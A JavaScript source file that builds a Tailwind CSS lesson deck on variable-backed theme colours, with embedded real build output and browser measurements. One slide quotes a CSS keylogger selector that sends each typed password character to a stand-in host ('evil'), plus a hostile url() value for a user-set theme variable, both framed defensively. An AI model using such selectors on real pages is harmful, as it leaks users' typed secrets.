/**
 * twc-06-1 — Tailwind CSS · Chương 6 · Bài 6.1 "MỘT lớp, đúng ở CẢ hai theme" (bài web tw-6-1-mot-lop). Soạn máy nhà 18/11/2026 (bu1).
 * Số đo THẬT: scratchpad/twc/demo/t6-1.txt (Tailwind 3.4.19 / 4.3.5) + anh.mjs (Chromium Playwright) — đóng băng bằng dong.mjs.
 */
/*DU_LIEU*/
const DU_LIEU = {
 "t6-1:co": "$ npx tailwindcss -c mot.config.js -i in.css -o mot.css 2>&1 | tail -1; tr -d '\\n' < mot.css | grep -oE '\\.text-text-[a-z]+ *\\{[^}]*\\}' | sed 's/  */ /g'\nDone in 177ms.\n.text-text-muted { color: var(--text-muted)}\n.text-text-primary { color: var(--text-primary)}\n.text-text-secondary { color: var(--text-secondary)}",
 "t6-1:file:mot.html": "<p class=\"text-text-primary text-text-secondary text-text-muted\"></p>\n",
 "t6-1:file:mot.config.js": "module.exports = { content: ['./mot.html'], corePlugins: { preflight: false },\n  theme: { extend: { colors: { text: {\n    primary: 'var(--text-primary)', secondary: 'var(--text-secondary)', muted: 'var(--text-muted)',\n  } } } } };\n",
 "t6-1:file:in.css": "@tailwind utilities;\n",
 "t6-1:kho": "$ grep -nE 'primary: \"var|--text-primary:' tailwind.config.ts src/app/globals.css | cut -c1-80\ntailwind.config.ts:104:           primary: \"var(--text-primary)\",\nsrc/app/globals.css:21:    --text-primary: #050505;\nsrc/app/globals.css:99:    --text-primary: #e4e6eb;\nsrc/app/globals.css:151:    --text-primary: #050505;\nsrc/app/globals.css:473:    --text-primary: #e4e6eb;\nsrc/app/globals.css:839:  --text-primary: #e4e6eb;\nsrc/app/globals.css:4321:  --text-primary: oklch(20% 0.025 300);\nsrc/app/globals.css:4345:  --text-primary: oklch(96% 0.008 295);\n$ for c in text-text-muted text-text-primary text-text-secondary; do printf \"  %-20s %5d\\n\" $c $(grep -rhoE \"\\b$c\\b\" src --include=*.tsx | wc -l); done; printf \"  %-20s %5d\\n\" \"(lightbg/card/surface/border)\" $(grep -rhoE \"\\b[a-z]+-light(bg|card|surface|border)\\b\" src --include=*.tsx | wc -l)\n  text-text-muted       3623\n  text-text-primary     3153\n  text-text-secondary   1811\n  (lightbg/card/surface/border)     0",
 "t6-1:ngoac": "$ printf \"  %-32s %5d\\n\" \"text-[var(--text-secondary)]\" $(grep -rhoE 'text-\\[var\\(--text-secondary\\)\\]' src --include=*.tsx | wc -l); printf \"  %-32s %5d\\n\" \"moi lop [var(--...)]\" $(grep -rhoE '[a-z-]+-\\[var\\(--[a-z0-9-]+\\)\\]' src --include=*.tsx | wc -l)\n  text-[var(--text-secondary)]       409\n  moi lop [var(--...)]             13015\n$ grep -rhoE '[a-z-]+-\\[var\\(--[a-z0-9-]+\\)\\]' src --include=*.tsx | sort | uniq -c | sort -rn | head -5\n   2025 text-[var(--w-text-3)]\n   1431 text-[var(--w-text-2)]\n   1113 border-[var(--w-border)]\n    706 border-[var(--border-color)]\n    618 bg-[var(--bg-surface-hover)]",
 "t6-1:typo": "$ npx tailwindcss -c typo.config.js -i in.css -o typo.css 2>&1 | tail -1; tr -d '\\n' < typo.css | sed 's/  */ /g'; echo\nDone in 168ms.\n.text-\\[var\\(--text-secondry\\)\\] { color: var(--text-secondry)}",
 "t6-1:file:typo.html": "<p class=\"text-[var(--text-secondry)]\"></p>\n",
 "t6-1:file:typo.config.js": "module.exports = { content: ['./typo.html'], corePlugins: { preflight: false } };\n",
 "t6-1:v4": "$ npx @tailwindcss/cli -i v.css -o ov.css 2>&1 | tail -1; tr -d '\\n' < ov.css | grep -oE '\\.[a-z]+-[^{]*\\{[^}]*\\}' | sed 's/  */ /g'\nDone in 36ms\n.w-\\(--progress\\) { width: var(--progress);}\n.text-\\(--text-secondary\\) { color: var(--text-secondary);}\n.text-\\[var\\(--text-secondary\\)\\] { color: var(--text-secondary);}",
 "t6-1:file:v.html": "<p class=\"text-(--text-secondary) text-[var(--text-secondary)] w-(--progress)\"></p>\n",
 "t6-1:file:v.css": "@import \"tailwindcss/utilities.css\" source(none);\n@source \"./v.html\";\n",
 "t6-1:trang": "$ npx tailwindcss -c t61.config.js -i in.css -o p.css 2>&1 | tail -1; echo \"$(grep -c '^\\.' p.css) quy tac:\"; grep -oE '^\\.[^ {]+' p.css | tr '\\n' ' '\nDone in 155ms.\n23 quy tac:\n.m-0 .my-1 .mt-2 .flex .h-\\[10px\\] .w-\\[var\\(--progress\\)\\] .flex-1 .rounded .rounded-xl .border-2 .border-solid .border-line .bg-card .bg-slate-200 .p-4 .text-lg .text-sm .font-bold .text-\\[var\\(--text-secondry\\)\\] .text-\\[var\\(--text-secondry\\2c .text-text-muted .text-text-primary .text-text-secondary ",
 "t6-1:file:p.html": "<!doctype html><html class=\"__T__\"><head><meta charset=\"utf-8\"><link rel=\"stylesheet\" href=\"p.css\"><style>\n  /* gia tri THAT tu frontend/src/app/globals.css (17/11/2026) */\n  :root { --bg-primary: #f0f2f5; --bg-card: #ffffff; --border-color: #dddfe2; --text-primary: #050505; --text-secondary: #65676b; --text-muted: #686b70; }\n  html.theme-dark { --bg-primary: #18191a; --bg-card: #242526; --border-color: #3e4042; --text-primary: #e4e6eb; --text-secondary: #b0b3b8; --text-muted: #8a8d91; }\n  body { margin: 0; padding: 14px; background: var(--bg-primary); font: 16px system-ui, sans-serif; display: flex; gap: 12px; }\n  .bar { height: 10px; border-radius: 5px; background: #0891b2; }\n</style></head><body>\n  <div id=\"the\" class=\"flex-1 rounded-xl border-2 border-solid border-line bg-card p-4\">\n    <h3 id=\"h\" class=\"m-0 text-lg font-bold text-text-primary\">Bài 6.1 · Biến CSS</h3>\n    <p id=\"phu\" class=\"my-1 text-text-secondary\">Một lớp, hai theme</p>\n    <p id=\"mo\" class=\"my-1 text-sm text-text-muted\">cập nhật 17/11</p>\n    <p id=\"sai\" class=\"my-1 text-[var(--text-secondry)]\">lớp gõ sai tên biến</p>\n    <p id=\"du\" class=\"my-1 text-[var(--text-secondry,#c0392b)]\">gõ sai + có dự phòng</p>\n    <div class=\"mt-2 h-[10px] rounded bg-slate-200\"><div id=\"tien\" class=\"bar w-[var(--progress)]\"></div></div>\n  </div>\n  <aside id=\"ben\" class=\"flex-1 rounded-xl p-4\" style=\"--text-primary:#ffffff; --text-secondary:#c7d2fe; --text-muted:#a5b4fc; --bg-card:#1a1a2e; --border-color:#6366f1; background:#0b0b16\">\n    <div id=\"the2\" class=\"rounded-xl border-2 border-solid border-line bg-card p-4\">\n      <h3 id=\"h2\" class=\"m-0 text-lg font-bold text-text-primary\">Bài 6.1 · Biến CSS</h3>\n      <p id=\"phu2\" class=\"my-1 text-text-secondary\">CÙNG lớp, khác màu</p>\n      <p class=\"my-1 text-sm text-text-muted\">vì biến định nghĩa lại ở aside</p>\n    </div>\n  </aside>\n  <script>document.getElementById('tien').style.setProperty('--progress', 62 + '%')</script>\n</body></html>\n",
 "t6-1:file:t61.config.js": "module.exports = { content: ['./p.html'], corePlugins: { preflight: false },\n  theme: { extend: { colors: {\n    card: 'var(--bg-card)', line: 'var(--border-color)',\n    text: { primary: 'var(--text-primary)', secondary: 'var(--text-secondary)', muted: 'var(--text-muted)' },\n  } } } };\n",
 "anh-twc-6-1:sang": {
  "url": "http://127.0.0.1:20161/c61/sang.html",
  "vp": [
   820,
   212
  ],
  "rect": {
   "#the": [
    14,
    14,
    392,
    184
   ],
   "#ben": [
    418,
    14,
    388,
    184
   ],
   "#sai": [
    32,
    114,
    356,
    22
   ],
   "#du": [
    32,
    140,
    356,
    22
   ],
   "#tien": [
    32,
    170,
    221,
    10
   ],
   "#h": [
    32,
    32,
    356,
    28
   ],
   "#h2": [
    452,
    48,
    320,
    28
   ]
  },
  "console": [],
  "ketQua": {
   "s": "{\"c\":{\"h\":\"rgb(5, 5, 5)\",\"phu\":\"rgb(101, 103, 107)\",\"mo\":\"rgb(104, 107, 112)\",\"sai\":\"rgb(0, 0, 0)\",\"du\":\"rgb(192, 57, 43)\",\"the\":\"rgb(0, 0, 0)\",\"h2\":\"rgb(255, 255, 255)\",\"phu2\":\"rgb(199, 210, 254)\"},\"bg\":\"rgb(255, 255, 255)\",\"bg2\":\"rgb(26, 26, 46)\",\"w\":\"220.719px\",\"p\":\"62%\"}"
  }
 },
 "anh-twc-6-1:toi": {
  "url": "http://127.0.0.1:20161/c61/toi.html",
  "vp": [
   820,
   212
  ],
  "rect": {
   "#the": [
    14,
    14,
    392,
    184
   ],
   "#sai": [
    32,
    114,
    356,
    22
   ],
   "#du": [
    32,
    140,
    356,
    22
   ]
  },
  "console": [],
  "ketQua": {
   "s": "{\"c\":{\"h\":\"rgb(228, 230, 235)\",\"phu\":\"rgb(176, 179, 184)\",\"mo\":\"rgb(138, 141, 145)\",\"sai\":\"rgb(0, 0, 0)\",\"du\":\"rgb(192, 57, 43)\",\"the\":\"rgb(0, 0, 0)\",\"h2\":\"rgb(255, 255, 255)\",\"phu2\":\"rgb(199, 210, 254)\"},\"bg\":\"rgb(36, 37, 38)\",\"bg2\":\"rgb(26, 26, 46)\",\"w\":\"220.719px\",\"p\":\"62%\"}"
  }
 }
};
/*HET_DU_LIEU*/
import { lamDeck, tsx, css, html, tn, br, box, two, steps, kw, c, cmp, meter } from './_twc-en.mjs';

export const deck = { key: 'twc-06-1', code: 'TWC 6.1', title: 'One class, correct in both themes', sub: 'Chapter 6 · Lesson 6.1' };
const O = (k) => { const v = DU_LIEU[`t6-1:${k}`]; if (v === undefined) throw new Error('thiếu ' + k); return v; };
const A = (k) => { const v = DU_LIEU[`anh-twc-6-1:${k}`]; if (!v) throw new Error('thiếu ảnh ' + k); return v; };
const D = (...a) => `<div>${a.join('')}</div>`;
const doan = (k, dau) => { const ls = O(k).split('\n'); const i = ls.findIndex((l) => l.startsWith('$ ') && l.includes(dau)); if (i < 0) throw new Error('không thấy ' + dau + ' trong ' + k); const r = []; for (let j = i + 1; j < ls.length && !ls[j].startsWith('$ '); j++) r.push(ls[j]); return r; };
const B = (ten, o) => br('twc-06-1', ten, { vp: 820, ...o });
const V3 = 'terminal — home lab · Node 22.22.2 · Tailwind 3.4.19 (real)', V4 = 'terminal — home lab · Node 22.22.2 · Tailwind 4.3.5 (real)', KHO = 'frontend/ of cuongthai.com · 18/11/2026 (real)';
const trim = (ls) => ls.filter((l) => !/^Done in/.test(l));
const vn = (n) => n.toLocaleString('en-US');

// ── số đo (chạy thật t6-1 · máy nhà 18/11/2026)
const MOT = trim(doan('co', 'mot.config.js'));
const DONG = doan('kho', 'grep -nE'), DEM = doan('kho', 'for c in');
const NG = doan('ngoac', 'printf'), TOP = doan('ngoac', 'sort | uniq');
const TYPO = trim(doan('typo', 'typo.config.js')), V4O = trim(doan('v4', 'ov.css'));
const so = (l) => +l.trim().split(/\s+/).at(-1);
const nMuted = so(DEM[0]), nPri = so(DEM[1]), nSec = so(DEM[2]), nLight = so(DEM[3]), nText = nMuted + nPri + nSec;
const nNgoac = so(NG[0]), nMoiNgoac = so(NG[1]);
const SA = JSON.parse(A('sang').ketQua.s), ST = JSON.parse(A('toi').ketQua.s);
const R = A('sang').rect;
const lum = (rgb) => { const v = rgb.match(/\d+/g).slice(0, 3).map((x) => { x /= 255; return x <= 0.03928 ? x / 12.92 : ((x + 0.055) / 1.055) ** 2.4; }); return 0.2126 * v[0] + 0.7152 * v[1] + 0.0722 * v[2]; };
const tuongPhan = (a, b) => { const [x, y] = [lum(a), lum(b)].sort((p, q) => q - p); return (x + 0.05) / (y + 0.05); };
const tpSai = tuongPhan(ST.c.sai, ST.bg).toFixed(2), tpDung = tuongPhan(ST.c.h, ST.bg).toFixed(1);
if (!MOT.join(' ').includes('.text-text-primary { color: var(--text-primary)}')) throw new Error('cơ chế đổi');
if (nLight !== 0 || nText < 8000) throw new Error('đếm kho đổi');
if (!TYPO[0].includes('var(--text-secondry)')) throw new Error('typo đổi');
if (SA.c.h !== 'rgb(5, 5, 5)' || ST.c.h !== 'rgb(228, 230, 235)' || ST.c.sai !== 'rgb(0, 0, 0)' || SA.c.h2 !== 'rgb(255, 255, 255)' || SA.p !== '62%') throw new Error('Chromium đổi');

const CFG = `// tailwind.config.ts (line 104 of the real file)
colors: {
  text: {
    primary:   "var(--text-primary)",
    secondary: "var(--text-secondary)",
    muted:     "var(--text-muted)",
  },
},`;
const GCSS = `/* src/app/globals.css (real values) */
:root           { --text-primary: #050505; }  /* light */
html.theme-dark { --text-primary: #e4e6eb; }  /* dark  */`;
const SCOPE = `<div class="bg-card text-text-primary">
  <!-- normal theme values -->
  <aside style="--text-primary: #ffffff;
                --bg-card: #1a1a2e">
    <div class="bg-card text-text-primary">
      <!-- SAME classes, different colours -->
    </div>
  </aside>
</div>`;

export const S = [
  { cover: true, nhan: 'Chapter 6 · Lesson 6.1', t: 'ONE class,<br>correct in BOTH themes', sub: 'Chapter 5 measured the design that failed. This is the one that won in the same codebase — and the mechanism is three lines',
    en: 'Lesson six point one opens chapter six. Chapter five measured a design that failed. This is the design that won in the same codebase, and the mechanism is three lines.' },
  { t: 'What you will take away from this lesson', to: true, giua: true, body: `<ul>
    <li>The mechanism: <code>var(--x)</code> in the config ⇒ Tailwind emits the <b>variable</b>, the browser resolves it</li>
    <li>Why it <b>cannot</b> be half-applied — the bug class disappears instead of being caught</li>
    <li>Measured: <b>${vn(nText)}</b> uses vs <b>${nLight}</b> — and the same page in two themes in Chromium</li>
    <li>Config layer vs <code>text-[var(--x)]</code>: <b>${vn(nNgoac)}</b> bracket uses of one variable, and the typo nobody sees</li>
    <li>What a variable can hold, <b>scoping</b>, and the undefined-variable trap — measured</li></ul>`,
    en: `Five takeaways: the mechanism; why it cannot be half-applied; the measured outcome, ${nText} uses versus zero; config layer versus bracket values; and what a variable can hold, scoping, and the undefined-variable trap.` },
  { t: 'The mechanism: three lines', body: two(D(tsx(CFG, { sm: true }), css(GCSS, { sm: true })),
    D(tn(['$ npx tailwindcss -c mot.config.js -i in.css -o mot.css', ...MOT].join('\n'), { fs: 15, wrap: 58, title: V3 }),
      box('Tailwind never resolves it', 'It writes <code>var(--text-primary)</code> literally. Resolution happens in the <b>browser</b>, per element, at paint time.', 'lam'),
      box('Toggle one class on &lt;html&gt;', 'Add <code>theme-dark</code> and every element using the class re-resolves. No variant, no second class, no rebuild.', 'xanh')), 'r46'),
    en: 'The mechanism. The config maps text primary to var dash dash text primary; globals dot css gives the variable a light and a dark value. Tailwind emits the variable literally. The browser resolves it, so toggling one class on html re-colours everything.' },
  { t: 'Why this cannot be half-applied', body: two(cmp(['', 'paired palette (chapter 5)', 'variable-backed (this chapter)'], [
      ['classes per role', '<b>2</b> — <code>bg-lightcard dark:bg-darkcard</code>', '<b>1</b> — <code>bg-card</code>'],
      ['the mistake', 'write the dark half, forget the light half', 'nothing to forget'],
      ['when you notice', 'only when someone switches theme', 'never happens'],
      ['correct by', 'discipline at every call site', '<b>construction</b>']], { hl: [3] }),
    D(box('The bug class disappears', 'Chapter 5\'s failure was writing <code>bg-darkcard</code> and forgetting its light counterpart — invisible until a theme switch. Here there is only one class to write.', 'xanh'),
      box('Rule of thumb', 'A colour whose correct use needs a <b>second step</b> will get half-applied. Remove the second step.', 'lam')), 'r64'),
    en: 'Why it cannot be half-applied. The paired palette needs two classes per role and the mistake shows only when someone switches theme. The variable-backed class is one class, correct by construction. The whole bug class disappears rather than being caught.' },
  { t: 'The measured outcome — same repo, two designs', body: two(D(tn(['$ grep … text-text-* / *-light* src --include=*.tsx | wc -l', ...DEM].join('\n'), { fs: 16, wrap: 58, title: KHO }),
      meter([['text-text-muted', nMuted, '#0891b2'], ['text-text-primary', nPri, '#0891b2'], ['text-text-secondary', nSec, '#0891b2']], { w: 540, nhan: 250, don: 'uses', fs: 15 })),
    D(box(`${vn(nText)} vs ${nLight}`, 'The variable-backed family against the paired palette it was meant to replace. As clear an outcome as a codebase ever gives you.', 'xanh'),
      box('August 2026: 4,304 — November: ' + vn(nText), 'Same three classes, and the number roughly doubled in three months. The light half is still at zero.', 'lam'),
      tn(DONG.slice(0, 3).join('\n'), { fs: 14, wrap: 60, title: KHO })), 'r55'),
    en: `The measured outcome. Today text-text-muted, primary and secondary are used ${nText} times. The four light-palette colours: zero. In August it was four thousand three hundred and four; the family keeps growing, the paired palette stays at zero.` },
  { t: 'In Chromium: the same page, two themes', body: D(two(B('sang', { url: '127.0.0.1:20161/c61/sang.html', h: 212, w: 540 }),
      B('toi', { url: '127.0.0.1:20161/c61/toi.html · html.theme-dark', h: 212, w: 540 })),
    cmp(['element (class)', 'light — computed', 'dark — computed'], [
      ['h3 <code>text-text-primary</code>', SA.c.h, ST.c.h], ['p <code>text-text-secondary</code>', SA.c.phu, ST.c.phu], ['p <code>text-text-muted</code>', SA.c.mo, ST.c.mo], ['card <code>bg-card</code>', SA.bg, ST.bg]], { hl: [0] }),
    two(box('Only one thing changed', 'One class on <code>&lt;html&gt;</code>. Same CSS file, same markup, no rebuild — measured with <code>getComputedStyle</code>.', 'xanh'), box('Where the value comes from', 'The browser looks up <code>--text-primary</code> on the element, then its ancestors, up to <code>html.theme-dark</code> or <code>:root</code>.', 'lam'))),
    en: 'In Chromium, the same page and the same classes. Only one class on html changes. getComputedStyle shows every element re-resolving: primary text goes from near-black to light grey, the card from white to dark grey.' },
  { t: 'Why keep the config layer — measured', body: two(D(cmp(['', 'via config', 'via arbitrary value'], [
      ['you write', '<code>text-text-secondary</code>', '<code>text-[var(--text-secondary)]</code>'],
      ['variable name lives', '<b>once</b>, in the config', `at every call site (<b>${vn(nNgoac)}</b> here)`],
      ['autocomplete', 'yes', 'no'],
      ['a typo', 'an unknown class — visibly wrong', 'a valid class that resolves to <b>nothing</b>']], { hl: [3] }),
      tn(['$ grep -rhoE \'[a-z-]+-\\[var\\(--[a-z0-9-]+\\)\\]\' src | sort | uniq -c | sort -rn | head -5', ...TOP].join('\n'), { fs: 13, wrap: 62, title: KHO })),
    D(tn(['$ npx tailwindcss … # markup: text-[var(--text-secondry)]', ...TYPO].join('\n'), { fs: 14, wrap: 54, title: V3 }),
      box(`${vn(nMoiNgoac)} bracket-variable classes in the repo`, `August 2026: 281 uses of <code>text-[var(--text-secondary)]</code>; today ${vn(nNgoac)}. Same CSS, worse maintenance — worth migrating even though nothing is broken.`, 'do2'),
      tn(['$ npx @tailwindcss/cli …   # Tailwind 4 shorthand', ...V4O].join('\n'), { fs: 14, wrap: 54, title: V4 })), 'r55'),
    en: `Why keep the config layer. Both compile to the same CSS. But with the bracket form the variable name is repeated at every call site, ${nNgoac} times for one variable here, with no autocomplete. And a typo still builds: the class exists and resolves to nothing.` },
  { t: 'What a variable can hold', body: two(D(
      box('Colours', '<code>"var(--text-primary)"</code> — the main use; lesson 6.2 is its subtlety', 'lam'),
      box('Any length', '<code>spacing: { gutter: "var(--gutter)" }</code> — changes with <b>context</b>, not a breakpoint', 'lam'),
      box('Whole shadows / gradients', 'the 4-layer <code>premium-card</code> shadow as ONE variable — differs per theme', 'lam'),
      box('Values set from JavaScript', '<code>w-[var(--progress)]</code> — a runtime value with a <b>fixed</b> class', 'xanh')),
    D(tsx(`el.style.setProperty('--progress', pct + '%')`, { sm: true }), B('sang', { url: 'measured: --progress = ' + SA.p + ' ⇒ width ' + parseFloat(SA.w).toFixed(1) + 'px', h: 212, w: 600, markIn: true, mark: [[R['#tien'][0], R['#tien'][1] - 4, R['#tien'][2], R['#tien'][3] + 8]] }),
      box('Recall lesson 0.1', 'The generator never sees runtime values — it does not need to: the class is fixed, only the variable moves.', 'lam')), 'r46'),
    en: 'What a variable can hold. Colours, any length, whole multi-part shadows or gradients, and values set from JavaScript. Set dash dash progress to sixty-two percent and w-var-progress follows: the class is fixed, only the variable moves.' },
  { t: 'Scoping — where the real power is', body: two(D(html(SCOPE, { sm: true }),
      box('The 2026-07-02 Notes incident', 'Notes needed exactly this — a <b>scoped</b> theme. <code>.dark</code> could not give it: <code>:is(.dark *)</code> has no scope limit.', 'do2')),
    D(B('sang', { url: '127.0.0.1:20161/c61/sang.html · aside redefines 5 variables', h: 212, w: 560, markIn: true, mark: [[R['#ben'][0], R['#ben'][1], R['#ben'][2], R['#ben'][3]]] }),
      box('Same classes, nearer definition — no variant', `Variables cascade: the inner element resolves against the <b>nearest</b> ancestor. Measured: inside the aside <code>text-text-primary</code> = <code>${SA.c.h2}</code>; outside <code>${SA.c.h}</code>.`, 'xanh')), 'r46'),
    en: 'Scoping. Variables cascade, so you can redefine them on a subtree. The aside redefines five variables and the same classes render white on indigo. That is how you build a dark sidebar in a light page, and what the Notes feature needed in July.' },
  { t: 'Trap — a variable that is defined nowhere', body: two(D(B('toi', { url: 'dark theme · text-[var(--text-secondry)] (typo)', h: 212, w: 560, markIn: true, mark: [[R['#sai'][0], R['#sai'][1], R['#sai'][2], R['#sai'][3], 'invisible']] }),
      cmp(['', 'light', 'dark'], [['typo line', SA.c.sai, ST.c.sai + ` on ${ST.bg} = <b>${tpSai}:1</b>`], ['primary text', SA.c.h, `${ST.c.h} = ${tpDung}:1`]], { hl: [0] })),
    D(box('Invalid at computed-value time', 'An undefined <code>var()</code> makes the declaration <b>disappear</b>. <code>color</code> then inherits the parent — in light theme that looks intentional.', 'do2'),
      box('Nothing errors anywhere', 'The class exists in the CSS, the build is green, the console is silent. In dark theme the line is black on dark grey.', 'do2'),
      box('Fix: a fallback for anything load-bearing', '<code>var(--text-primary, #1c1e21)</code>. Measured: the fallback line stays red in both themes.', 'xanh')), 'r55'),
    en: `The trap: a variable defined nowhere. The declaration is invalid at computed-value time and silently disappears, so colour inherits the parent. In light theme it looks fine. In dark theme the contrast is ${tpSai} to one: invisible. A fallback value fixes it.` },
  { t: 'In real life — and the attacker\'s view', body: two(D(box('Every day', 'A hotel keycard says "room 512", not the room\'s lock code. Re-key the lock and the card still works; a different <b>wing</b> can map 512 to its own lock.', 'lam'),
      box('At work', 'A product team ships "custom brand colour" for each customer\'s workspace: one <code>--brand</code> set on the workspace root. Same components, no rebuild — exactly the scoping slide.', 'xanh')),
    D(box('The attacker\'s view: CSS can leak data', '<b>CSS keylogger (2018)</b>: attribute selectors like <code>input[value$="a"] { background: url(https://evil/a) }</code> sent each typed character of a React-controlled password field to a server.', 'do2'),
      box('Where variables come in', 'If users can set a theme variable, a value like <code>url(https://evil/track)</code> becomes a request whenever a <code>background</code> uses it.', 'do2'),
      box('Defence you can do', 'Validate user values (<code>^#[0-9a-f]{6}$</code>), set them via <code>style.setProperty</code> not string-built CSS, and add a CSP <code>img-src</code>.', 'xanh')), 'r46'),
    en: 'In real life: a keycard names a room, not a lock code. The attacker view: the twenty eighteen CSS keylogger leaked typed passwords with attribute selectors and background URLs. If users can set a theme variable, validate the value and add a content security policy.' },
  { t: 'Key terms of this lesson', body: `<div style="display:flex;flex-wrap:wrap;gap:12px">${[
      kw('CSS custom property', '--x, read with var(--x)'), kw('runtime resolution', 'the browser resolves, not Tailwind'), kw('variable-backed colour', 'one class, every theme'), kw('paired palette', 'two classes per role (chapter 5)'),
      kw('arbitrary value', 'text-[var(--x)]; v4: text-(--x)'), kw('scoping', 'redefine variables on a subtree'), kw('invalid at computed-value time', 'undefined var() ⇒ inherit'), kw('fallback', 'var(--x, #1c1e21)'),
    ].join('')}</div>`, to: true,
    en: 'Key terms: CSS custom property; runtime resolution; variable-backed colour; paired palette; arbitrary value; scoping; invalid at computed-value time; and the fallback.' },
  { t: 'Your turn — and what to keep', body: two(steps([
      `Count your bracket variables: ${c("grep -rhoE '[a-z-]+-\\[var\\(--[a-z0-9-]+\\)\\]' src | sort | uniq -c | sort -rn")}`,
      'Move the top one into the config as a named colour',
      `Toggle ${c('theme-dark')} in DevTools and check every text still reads`,
      `Search for undefined variables: grep every ${c('var(--')} name against your definitions`,
    ]), box('Keep these', '<ul><li><code>var(--x)</code> in the config ⇒ one class, every theme</li><li>Resolution happens in the browser, per element</li><li>Config layer beats brackets: one name, autocomplete</li><li>Scope by redefining variables on a subtree</li><li>Load-bearing variables get a fallback</li></ul>', 'lam'), ''),
    en: 'Your turn: count your bracket variables, move the top one into the config, toggle the dark theme and check every text, and search for undefined variables. Keep: variable in the config, one class, every theme; and fallbacks for anything load-bearing.' },
];
export const slides = lamDeck({ chuong: 'Chapter 6 — CSS variables as the theme mechanism', bai: '6.1' }, S);
